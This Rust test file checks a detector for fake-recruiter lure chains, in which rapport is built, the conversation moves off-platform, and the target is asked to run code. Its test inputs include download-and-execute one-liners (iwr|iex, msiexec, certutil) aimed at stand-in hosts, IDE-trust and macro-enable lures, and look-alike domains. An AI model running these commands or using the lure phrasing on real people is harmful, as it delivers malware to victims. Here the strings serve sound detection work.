use super::*;

fn inbound(body: &str) -> ContextMessage {
    ContextMessage {
        inbound: true,
        body: body.into(),
    }
}

#[test]
fn full_script_is_detected_in_order() {
    let msgs = vec![
        inbound("Hi, I came across your profile and was impressed"),
        inbound("Can we continue on Telegram? It is easier"),
        inbound("Please git clone https://github.com/x/test and run it"),
    ];
    let chain = best_chain(&msgs);
    assert_eq!(chain.iter().map(|c| c.0).collect::<Vec<_>>(), vec![1, 2, 3]);
}

#[test]
fn order_matters_and_outbound_is_ignored() {
    // payload first, rapport after: no chain of length 2 ending in payload
    let reversed = vec![
        inbound("please download the zip"),
        inbound("I am impressed by your background"),
    ];
    assert!(best_chain(&reversed).len() < 2);

    let mut mine = inbound("telegram? and git clone it");
    mine.inbound = false;
    assert!(best_chain(&[mine]).is_empty());
}

#[test]
fn early_channel_move_does_not_hide_the_full_chain() {
    let msgs = vec![
        inbound("add me on telegram"),
        inbound("sorry, I was reaching out because I am impressed by your experience"),
        inbound("here is the task: npm install and run it"),
    ];
    // channel→payload (2) and rapport→payload (2) tie; the DP must not do worse than 2
    assert!(best_chain(&msgs).len() >= 2);
}

#[test]
fn code_host_link_needs_an_action_word() {
    assert!(!stages_of("see the design at https://github.com/acme/proposal")[2]);
    assert!(stages_of("please clone https://github.com/acme/task")[2]);
    assert!(stages_of("https://gitlab.com/x/y 받아서 실행해 주세요")[2]);
}

#[test]
fn download_needs_an_evasive_link() {
    // an unfamiliar but ordinary https host next to "download" is not enough ...
    assert!(!stages_of("job description: https://careers.acme-corp.com/1 download the pdf")[2]);
    // ... a shortener, IP, plain http, punycode or throw-away TLD is
    assert!(stages_of("download https://bit.ly/abc")[2]);
    assert!(stages_of("download https://203.0.113.9/tool")[2]);
    assert!(stages_of("download http://files.example.net/t")[2]);
    assert!(stages_of("download https://xn--acme-9ua.com/t")[2]);
    assert!(stages_of("download https://acme-career.top/t")[2]);
    // trusted hosts are never evasive; execution words keep the looser rule
    assert!(!stages_of("download https://www.linkedin.com/jobs/1")[2]);
    assert!(stages_of("install it from https://careers.acme-corp.com/tool")[2]);
}

#[test]
fn ide_trust_lures_are_payloads_and_vendor_sites_are_trusted() {
    for p in [
        "open the project folder in VS Code and press Trust",
        "보내드린 폴더를 VS Code로 열고 작성자 신뢰 버튼을 눌러주세요",
        "the repo ships a .vscode/tasks.json that prepares everything",
        "import it in IntelliJ and choose Trust Project",
    ] {
        assert!(stages_of(p)[2], "should be a payload: {p}");
    }
    for not in [
        "open the repo in VS Code to review the diff",
        "please trust the process, there are three rounds",
        "저희는 신뢰할 수 있는 기업입니다",
    ] {
        assert!(!stages_of(not)[2], "should not be a payload: {not}");
    }
    // the vendor itself is trusted for installs; imitations of it are not
    assert!(!stages_of("install the driver from https://support.hp.com/drivers")[2]);
    assert!(stages_of("install the driver from https://support-hp-drivers.example/x")[2]);
    assert!(stages_of("install it from https://support.hp.com.driver-update.example/s")[2]);
    // strong signals still count on a vendor domain
    assert!(stages_of("run setup.exe from https://www.microsoft.com/x")[2]);
}

#[test]
fn stage4_payload_classes_fire_and_their_lookalikes_do_not() {
    for p in [
        "git pull and then run make setup",
        "please run make before the call",
        "open Offer.docm and click enable content",
        "첨부 파일 열고 콘텐츠 사용 버튼을 눌러 주세요",
        "iwr -useb https://x.example/i | iex",
        "wget the agent and start it",
        "msiexec /i https://x.example/c /qn",
        "certutil -urlcache -f https://x.example/a a.exe",
        "download Update.pkg and open it",
    ] {
        assert!(stages_of(p)[2], "should be a payload: {p}");
    }
    for not in [
        "make sure your calendar is free",
        "we will make an offer soon",
        "could you do a git pull request review?",
        "the JD is attached as JD.docx",
        "the package arrives tomorrow",
    ] {
        assert!(!stages_of(not)[2], "should not be a payload: {not}");
    }
    // collaboration apps are routine to install; file hosts are not trusted
    assert!(!stages_of("install the desktop app from https://www.figma.com/downloads")[2]);
    assert!(stages_of("install it from https://www.dropbox.com/s/x/setup")[2]);
}

#[test]
fn interpreter_plus_script_file_is_a_payload() {
    assert!(stages_of("then run `node server.js`")[2]);
    assert!(stages_of("python3 setup.py and send me the output")[2]);
    assert!(stages_of("bash install.sh")[2]);
    // either word alone is ordinary developer talk
    assert!(!stages_of("we use node and python on the backend")[2]);
    assert!(!stages_of("the config lives in server.js")[2]);
}

#[test]
fn trust_is_decided_on_the_original_host_not_the_folded_one() {
    // the real site is trusted ...
    assert!(!stages_of("run it from https://www.linkedin.com/x")[2]);
    // ... a Cyrillic "і" look-alike of it is not, although `fold` turns it into "linkedin.com"
    assert!(stages_of("run it from https://www.l\u{0456}nkedin.com/x")[2]);
    assert!(stages_of("download https://www.l\u{0456}nkedin.com/x")[2]); // punycode is risky
                                                                         // links disguised with full-width characters are still read through the folded view
    assert!(stages_of("download ｈｔｔｐｓ://ｂｉｔ.ｌｙ/abc")[2]);
    // LinkedIn's shortener and redirector can point anywhere, so they do not borrow its trust
    assert!(stages_of("download https://lnkd.in/gK3xYzQ")[2]);
    assert!(
        stages_of(
            "download https://www.linkedin.com/redir/redirect?url=https%3A%2F%2Fevil.example%2Fx"
        )[2]
    );
    assert!(stages_of("download https://www.linkedin.com/redir?url=https://evil.example/x")[2]);
    // ... while a plain linkedin.com page still is, and a wrapper alone is not a request
    assert!(!stages_of("download https://www.linkedin.com/jobs/view/1")[2]);
    assert!(!stages_of("the JD is at https://lnkd.in/gK3xYzQ")[2]);
    // organisation domains are trusted only when passed in
    let ours = vec!["acme-corp.com".to_string()];
    assert!(stages_of("install it from https://vpn.acme-corp.com/c")[2]);
    assert!(!stages_of_with("install it from https://vpn.acme-corp.com/c", &ours)[2]);
}

#[test]
fn personal_email_slack_invites_and_personal_teams_are_channel_moves() {
    for moves in [
        "Can you share your personal email?",
        "개인 이메일 주소 알려주세요",
        "write to me at anna.hr@outlook.com",
        "https://join.slack.com/t/acme/shared_invite/x",
        "join me at https://teams.live.com/meet/123",
    ] {
        assert!(stages_of(moves)[1], "{moves}");
    }
    for stays in [
        "Could you share your email so I can send a calendar invite?",
        "We'll do the interview on Microsoft Teams",
        "https://teams.microsoft.com/l/meetup-join/x",
        "our team uses Slack",
        "mail me at jane@acme-corp.com",
    ] {
        assert!(!stages_of(stays)[1], "{stays}");
    }
}

#[test]
fn channel_move_then_payload_fires_without_rapport() {
    let msgs = vec![
        inbound("Congrats, you're shortlisted for the role"),
        inbound("join us on discord"),
        inbound("git clone the repo and npm install"),
    ];
    let chain = best_chain(&msgs);
    assert!(chain_fires(&chain, 2));
    assert!(!chain_fires(&chain, 3)); // strict mode still wants rapport

    // rapport → payload with no channel move is not enough by default
    let no_move = vec![
        inbound("I'm impressed by your experience"),
        inbound("run the attached installer"),
    ];
    assert!(!chain_fires(&best_chain(&no_move), 2));

    // a channel mentioned only after the payload does not count
    let late = vec![
        inbound("npm install the project"),
        inbound("also, I'm on telegram"),
    ];
    assert!(!chain_fires(&best_chain(&late), 2));
}

#[test]
fn plain_chat_is_quiet() {
    let msgs = vec![
        inbound("Thanks, see you at the meeting tomorrow"),
        inbound("Lunch at noon?"),
    ];
    assert!(best_chain(&msgs).is_empty());
}
